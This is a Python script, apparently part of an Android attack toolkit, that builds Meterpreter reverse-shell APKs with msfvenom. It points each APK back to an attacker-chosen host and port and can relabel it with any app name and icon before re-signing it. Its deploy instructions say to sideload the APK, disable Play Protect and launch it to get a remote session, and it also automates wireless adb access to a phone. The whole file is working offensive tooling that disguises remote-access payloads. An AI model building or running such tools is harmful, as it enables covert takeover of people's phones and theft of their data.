#!/usr/bin/env python3
"""
builder.py — APK builder with build history.
"""

import os, re, shutil, subprocess, sys, time, json
import xml.etree.ElementTree as ET
import tempfile
from pathlib import Path

BASE_DIR       = Path(__file__).resolve().parent
APK_DIR        = BASE_DIR / "apk-build"
DB_DIR         = BASE_DIR / "build-db"
BUILD_DB_FILE  = DB_DIR / "build_meter.txt"
ADB_STATE_FILE = DB_DIR / "adb_state.json"
ADB_SCRIPT     = BASE_DIR / "devices-usb.bash"

# ---------- dirs + db ----------

def ensure_dirs():
    APK_DIR.mkdir(parents=True, exist_ok=True)
    DB_DIR.mkdir(parents=True, exist_ok=True)

def load_db():
    ensure_dirs()
    if not BUILD_DB_FILE.exists():
        return {"builds": [], "default": None}
    try:
        data = json.loads(BUILD_DB_FILE.read_text())
        if not isinstance(data, dict):
            raise ValueError("not a dict")
        data.setdefault("builds", [])
        data.setdefault("default", None)
        return data
    except Exception as e:
        print(f"[!] Could not load {BUILD_DB_FILE}: {e}")
        return {"builds": [], "default": None}

def save_db(data):
    ensure_dirs()
    BUILD_DB_FILE.write_text(json.dumps(data, indent=2))

def add_build(name, apk_filename, lhost, lport, payload):
    db = load_db()
    existing = {b["name"] for b in db["builds"]}
    original, i = name, 2
    while name in existing:
        name = f"{original}-{i}"
        i += 1
    entry = {
        "name": name,
        "apk_filename": apk_filename,
        "lhost": lhost,
        "lport": lport,
        "payload": payload,
        "created": time.strftime("%Y-%m-%d %H:%M:%S"),
        "last_used": None,
    }
    db["builds"].append(entry)
    db["default"] = name
    save_db(db)
    return entry

def get_apk_path(build):
    return APK_DIR / build["apk_filename"]

def check_apk_exists(build):
    return get_apk_path(build).exists()

def mark_used(name):
    db = load_db()
    for b in db["builds"]:
        if b["name"] == name:
            b["last_used"] = time.strftime("%Y-%m-%d %H:%M:%S")
    db["default"] = name
    save_db(db)

def find_build(name):
    for b in load_db()["builds"]:
        if b["name"] == name:
            return b
    return None

def migrate_legacy():
    old = Path(os.path.expanduser("~/.android_mtr_last.txt"))
    if not old.exists():
        return
    db = load_db()
    if db["builds"]:
        try:
            old.unlink()
        except Exception:
            pass
        return
    try:
        data = {}
        for line in old.read_text().splitlines():
            if "=" in line:
                k, v = line.split("=", 1)
                data[k.strip()] = v.strip()
        if "apk" not in data:
            old.unlink()
            return
        old_apk = Path(data["apk"])
        apk_filename = old_apk.name
        name = old_apk.stem
        if old_apk.exists():
            APK_DIR.mkdir(parents=True, exist_ok=True)
            target = APK_DIR / apk_filename
            if not target.exists():
                shutil.move(str(old_apk), str(target))
                print(f"[+] Migrated APK: {old_apk} -> {target}")
            else:
                print(f"[!] {target} already exists — left original alone")
        else:
            print(f"[!] Old APK not found at {old_apk} — will show as missing")
        entry = {
            "name": name,
            "apk_filename": apk_filename,
            "lhost": data.get("lhost", "192.168.43.12"),
            "lport": int(data.get("lport", 4444)),
            "payload": data.get("payload", "android/meterpreter/reverse_tcp"),
            "created": data.get("created", time.strftime("%Y-%m-%d %H:%M:%S")),
            "last_used": None,
        }
        db["builds"].append(entry)
        db["default"] = name
        save_db(db)
        print(f"[+] Migrated metadata -> {BUILD_DB_FILE}")
        old.unlink()
    except Exception as e:
        print(f"[!] Legacy migration failed: {e}")

# ---------- network helpers ----------

def list_ips():
    ips = []
    try:
        out = subprocess.check_output(["ip", "-4", "-o", "addr", "show"], text=True)
        for line in out.splitlines():
            m = re.search(r"\d+:\s+(\S+)\s+inet\s+(\d+\.\d+\.\d+\.\d+)", line)
            if m and m.group(1) != "lo":
                ips.append((m.group(1), m.group(2)))
    except Exception:
        pass
    return ips

def show_network():
    ips = list_ips()
    print("\n[+] Exposed network interfaces:")
    if not ips:
        print("    (none — is Wi-Fi connected?)")
        return []
    for iface, ip in ips:
        print(f"    {iface:12s} {ip}")
    return ips

def pick_lhost():
    ips = list_ips()
    if not ips:
        return input("[?] LHOST (no interface detected): ").strip()
    print("\n[?] Local interfaces:")
    for i, (iface, ip) in enumerate(ips, 1):
        print(f"  {i}) {iface:12s} {ip}")
    raw = input(f"[?] LHOST [1-{len(ips)}] [1]: ").strip() or "1"
    if raw.isdigit() and 1 <= int(raw) <= len(ips):
        return ips[int(raw) - 1][1]
    return raw

def prompt_int(msg, default):
    raw = input(f"{msg} [{default}]: ").strip()
    return int(raw) if raw.isdigit() else default

def prompt_payload(default_tcp=True):
    print("\n[?] Payload type:")
    print("    1) tcp    android/meterpreter/reverse_tcp     (plain, faster)")
    print("    2) https  android/meterpreter/reverse_https   (TLS-wrapped, LAN-only)")
    d = "1" if default_tcp else "2"
    raw = input(f"[?] Choose [{d}]: ").strip() or d
    return "android/meterpreter/reverse_https" if raw == "2" else "android/meterpreter/reverse_tcp"

def port_lines(port):
    if not shutil.which("ss"):
        return []
    try:
        out = subprocess.check_output(["ss", "-ltnp"], stderr=subprocess.DEVNULL, text=True)
    except Exception:
        return []
    return [l for l in out.splitlines() if re.search(rf":{port}\b", l)]

def port_in_use(port):
    lines = port_lines(port)
    return lines[0].strip() if lines else None

# ---------- apk customization ----------

def customize_apk(apk_path, app_name, icon_path=None):
    if not shutil.which("apktool"):
        print("[-] apktool missing. Run: sudo apt install apktool")
        return False
    if not shutil.which("apksigner") or not shutil.which("zipalign"):
        print("[-] apksigner/zipalign missing. Run: sudo apt install apksigner zipalign")
        return False

    print(f"[*] Customizing APK appearance...")
    with tempfile.TemporaryDirectory() as tmpdir:
        decompile_dir = os.path.join(tmpdir, "dec")
        
        # 1. Decompile APK
        subprocess.call(["apktool", "d", "-f", "-o", decompile_dir, str(apk_path)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # 2. Change the App Name in AndroidManifest.xml
        manifest_path = os.path.join(decompile_dir, "AndroidManifest.xml")
        try:
            ET.register_namespace('android', 'http://schemas.android.com/apk/res/android')
            tree = ET.parse(manifest_path)
            root = tree.getroot()
            app = root.find("application")
            if app is not None:
                app.set("{http://schemas.android.com/apk/res/android}label", app_name)
            tree.write(manifest_path, encoding="utf-8", xml_declaration=True)
            print(f"    [+] App renamed to '{app_name}'")
        except Exception as e:
            print(f"    [!] Failed to edit manifest: {e}")

        # 3. Replace the Icon (if provided)
        if icon_path and os.path.exists(icon_path):
            for root_dir, dirs, files in os.walk(os.path.join(decompile_dir, "res")):
                if "ic_launcher.png" in files:
                    try:
                        shutil.copy(icon_path, os.path.join(root_dir, "ic_launcher.png"))
                    except Exception:
                        pass
            print(f"    [+] Custom icon injected")

        # 4. Rebuild APK
        unsigned_apk = os.path.join(tmpdir, "unsigned.apk")
        aligned_apk = os.path.join(tmpdir, "aligned.apk")
        subprocess.call(["apktool", "b", "-o", unsigned_apk, decompile_dir], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # 5. Zipalign
        subprocess.call(["zipalign", "-p", "4", unsigned_apk, aligned_apk], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # 6. Sign APK (uses default Android debug keystore)
        keystore = os.path.expanduser("~/.android/debug.keystore")
        if not os.path.exists(keystore):
            os.makedirs(os.path.dirname(keystore), exist_ok=True)
            subprocess.call(["keytool", "-genkey", "-v", "-keystore", keystore, 
                             "-storepass", "android", "-alias", "androiddebugkey", 
                             "-keypass", "android", "-keyalg", "RSA", "-keysize", "2048", 
                             "-validity", "10000", "-dname", "CN=Android Debug,O=Android,C=US"], 
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        final_apk = str(apk_path).replace(".apk", "_custom.apk")
        res = subprocess.call(["apksigner", "sign", "--ks", keystore, "--ks-pass", "pass:android", "--out", final_apk, aligned_apk], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        if res == 0:
            shutil.move(final_apk, str(apk_path))
            print(f"[+] Successfully customized and signed: {apk_path.name}")
            return True
        else:
            print("[-] Signing failed.")
            return False

# ---------- build ----------

def build_apk(name, lhost, lport, payload, app_name=None, icon_path=None):
    if not shutil.which("msfvenom"):
        print("[-] msfvenom not found in PATH")
        return None
    ensure_dirs()
    # ensure unique filename
    existing = {b["apk_filename"] for b in load_db()["builds"]}
    apk_filename = f"{name}.apk"
    i = 2
    while apk_filename in existing or (APK_DIR / apk_filename).exists():
        apk_filename = f"{name}-{i}.apk"
        i += 1
    out_path = APK_DIR / apk_filename
    cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}", "-o", str(out_path)]
    print(f"\n[+] {' '.join(cmd)}\n")
    if subprocess.call(cmd) != 0:
        print("[-] msfvenom failed")
        return None
    print(f"\n[+] Raw APK: {out_path} ({out_path.stat().st_size} bytes)")
    
    if app_name or icon_path:
        customize_apk(out_path, app_name or name, icon_path)

    entry = add_build(name, apk_filename, lhost, lport, payload)
    print(f"[+] Saved build '{entry['name']}' -> {BUILD_DB_FILE}")
    return entry

def build_new():
    lhost = pick_lhost()
    if not lhost:
        print("[-] No LHOST"); return None
    lport = prompt_int("[?] LPORT", 4444)
    payload = prompt_payload(default_tcp=True)
    name = input("[?] Build name (for history) [meterpreter]: ").strip() or "meterpreter"
    
    print("\n[?] Customize how it looks on the phone:")
    app_name = input("[?] App display name (e.g. 'TCP Shell' or 'Met HTTPS') [MainActivity]: ").strip() or "MainActivity"
    icon_path = input("[?] Path to custom PNG icon (Enter to skip): ").strip()
    if icon_path and not os.path.exists(icon_path):
        print("[-] Icon file not found. Skipping icon.")
        icon_path = None
        
    return build_apk(name, lhost, lport, payload, app_name=app_name, icon_path=icon_path)

def build_auto():
    ips = list_ips()
    if not ips:
        print("[-] No non-loopback interface."); return None
    iface, ip = ips[0]
    print(f"\n[+] Auto-detected: {iface} -> {ip}")
    if len(ips) > 1:
        for i, (i2, ip2) in enumerate(ips, 1):
            print(f"    {i}) {i2:12s} {ip2}")
        raw = input(f"[?] Use which? [1-{len(ips)}] [1]: ").strip() or "1"
        if raw.isdigit() and 1 <= int(raw) <= len(ips):
            iface, ip = ips[int(raw) - 1]
    print(f"[+] Using LHOST={ip}")
    lport = prompt_int("[?] LPORT", 4444)
    payload = prompt_payload(default_tcp=True)
    name = input("[?] Build name (for history) [meterpreter]: ").strip() or "meterpreter"
    
    print("\n[?] Customize how it looks on the phone:")
    app_name = input("[?] App display name (e.g. 'TCP Shell' or 'Met HTTPS') [MainActivity]: ").strip() or "MainActivity"
    icon_path = input("[?] Path to custom PNG icon (Enter to skip): ").strip()
    if icon_path and not os.path.exists(icon_path):
        print("[-] Icon file not found. Skipping icon.")
        icon_path = None

    return build_apk(name, ip, lport, payload, app_name=app_name, icon_path=icon_path)

def build_from_existing():
    db = load_db()
    if not db["builds"]:
        print("[-] No builds in history. Choose 'Build NEW' first.")
        return None
    list_builds(db)
    raw = input("\n[?] Rebuild which? (name or number, Enter=cancel): ").strip()
    if not raw:
        return None
    build = None
    if raw.isdigit():
        idx = int(raw) - 1
        if 0 <= idx < len(db["builds"]):
            build = db["builds"][idx]
    else:
        build = find_build(raw)
    if not build:
        print(f"[-] Build not found: {raw}"); return None
    print(f"\n[+] Rebuilding '{build['name']}' with same config")
    return build_apk(build["name"], build["lhost"], int(build["lport"]), build["payload"])

def list_builds(db=None):
    db = db or load_db()
    builds = db["builds"]
    default = db.get("default")
    if not builds:
        print("\n[+] No builds yet.")
        return
    print(f"\n[+] Build history  ({len(builds)} build(s))")
    print("=" * 78)
    print(f"    {'#':>3}  {'NAME':20s} {'LHOST':16s} {'LPORT':>5}  {'APK?':5s} {'DEFAULT':7s}")
    print("-" * 78)
    for i, b in enumerate(builds, 1):
        apk_ok = "yes" if check_apk_exists(b) else "MISS"
        is_def = "*" if b["name"] == default else ""
        print(f"    {i:>3}  {b['name']:20s} {b['lhost']:16s} {b['lport']:>5}  {apk_ok:5s} {is_def:7s}")
    print("=" * 78)
    print(f"    DB file : {BUILD_DB_FILE}")
    print(f"    APK dir : {APK_DIR}")

def show_build_details():
    name = input("[?] Build name: ").strip()
    b = find_build(name)
    if not b:
        print(f"[-] Not found: {name}"); return
    apk_path = get_apk_path(b)
    print(f"\n[+] Build '{b['name']}':")
    for k in ("apk_filename", "lhost", "lport", "payload", "created", "last_used"):
        print(f"    {k:15s}: {b.get(k)}")
    print(f"    full_path      : {apk_path}")
    print(f"    exists         : {apk_path.exists()}")
    if apk_path.exists():
        print(f"    size           : {apk_path.stat().st_size} bytes")

def print_deploy_instructions(entry):
    listener = port_in_use(int(entry["lport"]))
    apk_path = get_apk_path(entry)
    print("\n" + "=" * 60)
    print("  APK READY")
    print("=" * 60)
    print(f"  Name    : {entry['name']}")
    print(f"  APK     : {apk_path}")
    print(f"  LHOST   : {entry['lhost']}")
    print(f"  LPORT   : {entry['lport']}")
    print(f"  PAYLOAD : {entry['payload']}")
    print("=" * 60)
    if listener:
        print(f"\n[!] Port {entry['lport']} already in use: {listener}")
    print("\n  Next steps:")
    print("    1. Deploy APK to phone (Bluetooth / HTTP / Files app)")
    print("    2. Enable 'Install unknown apps' + disable Play Protect if needed")
    print("    3. TAP THE APP ICON ONCE — it may flash and close (normal)")
    print("    4. On Parrot: python3 cli.py -> [2] CONNECT")
    print("=" * 60)

# ---------- adb / usb ----------

def load_adb_state():
    ensure_dirs()
    if not ADB_STATE_FILE.exists():
        return {"phone_ip": None, "tcp_port": 5555}
    try:
        return json.loads(ADB_STATE_FILE.read_text())
    except Exception:
        return {"phone_ip": None, "tcp_port": 5555}

def save_adb_state(state):
    ensure_dirs()
    ADB_STATE_FILE.write_text(json.dumps(state, indent=2))

def adb_setup_mode():
    if not shutil.which("adb"):
        print("[-] adb not found. sudo apt install adb")
        return
    state = load_adb_state()
    default_ip = state.get("phone_ip") or "192.168.43.152"
    default_port = state.get("tcp_port") or 5555
    phone_ip = input(f"[?] Phone IP [{default_ip}]: ").strip() or default_ip
    port = prompt_int("[?] TCP port", default_port)
    state["phone_ip"] = phone_ip
    state["tcp_port"] = port
    save_adb_state(state)

    print("\n" + "=" * 60)
    print("  ADB / USB SETUP")
    print("=" * 60)
    print("  Prerequisites on the phone:")
    print("    1. Settings -> About -> tap Build number 7x")
    print("    2. Settings -> Developer options -> USB debugging ON")
    print("    3. Plug DATA USB cable, tap 'Allow' on popup")
    print("=" * 60)
    input("\n[enter] when ready...")

    if ADB_SCRIPT.exists():
        print(f"\n[*] Running {ADB_SCRIPT.name} {phone_ip} {port}")
        subprocess.call(["bash", str(ADB_SCRIPT), phone_ip, str(port)])
        return

    print("\n[!] devices-usb.bash not found — running adb commands directly")
    print("\n=== Step 1: USB devices ===")
    subprocess.call(["adb", "devices"])
    print(f"\n=== Step 2: adb tcpip {port} ===")
    subprocess.call(["adb", "tcpip", str(port)])
    time.sleep(2)
    input("\n[!] Unplug USB cable now, then press Enter... ")
    print(f"\n=== Step 3: adb connect {phone_ip}:{port} ===")
    subprocess.call(["adb", "connect", f"{phone_ip}:{port}"])
    print("\n=== Step 4: final device list ===")
    subprocess.call(["adb", "devices"])

def adb_reconnect_only():
    if not shutil.which("adb"):
        print("[-] adb not found. sudo apt install adb")
        return
    state = load_adb_state()
    default_ip = state.get("phone_ip") or "192.168.43.152"
    default_port = state.get("tcp_port") or 5555
    phone_ip = input(f"[?] Phone IP [{default_ip}]: ").strip() or default_ip
    port = prompt_int("[?] TCP port", default_port)
    state["phone_ip"] = phone_ip
    state["tcp_port"] = port
    save_adb_state(state)
    print(f"[*] adb connect {phone_ip}:{port}")
    subprocess.call(["adb", "connect", f"{phone_ip}:{port}"])
    subprocess.call(["adb", "devices"])

# ---------- build menu ----------

def build_mode():
    migrate_legacy()
    while True:
        print("\n" + "=" * 60)
        print("  BUILD MODE — generate APK")
        print("=" * 60)
        print("  1. Build NEW apk   (choose IP / port / payload / name)")
        print("  2. Rebuild an existing build (from history)")
        print("  3. AUTO-build using detected network IP")
        print("  4. Show network interfaces")
        print("  5. List all builds (history + APK status)")
        print("  6. Show one build's full details")
        print("  7. ADB / USB setup (Wi-Fi adb via devices-usb.bash)")
        print("  8. ADB reconnect only (already in TCP mode)")
        print("  9. Back to main menu")
        print("=" * 60)
        c = input("[?] Choice [1]: ").strip() or "1"
        result = None
        if c == "1":
            result = build_new()
        elif c == "2":
            result = build_from_existing()
        elif c == "3":
            result = build_auto()
        elif c == "4":
            show_network(); continue
        elif c == "5":
            list_builds(); input("\n[enter] to continue..."); continue
        elif c == "6":
            show_build_details(); continue
        elif c == "7":
            adb_setup_mode(); input("\n[enter] to continue..."); continue
        elif c == "8":
            adb_reconnect_only(); input("\n[enter] to continue..."); continue
        elif c == "9":
            return
        else:
            print("[!] Invalid choice"); continue
        if result:
            print_deploy_instructions(result)
            input("\n[enter] to return to build menu...")

if __name__ == "__main__":
    try:
        build_mode()
    except KeyboardInterrupt:
        print("\n[!] Interrupted.")
        sys.exit(0)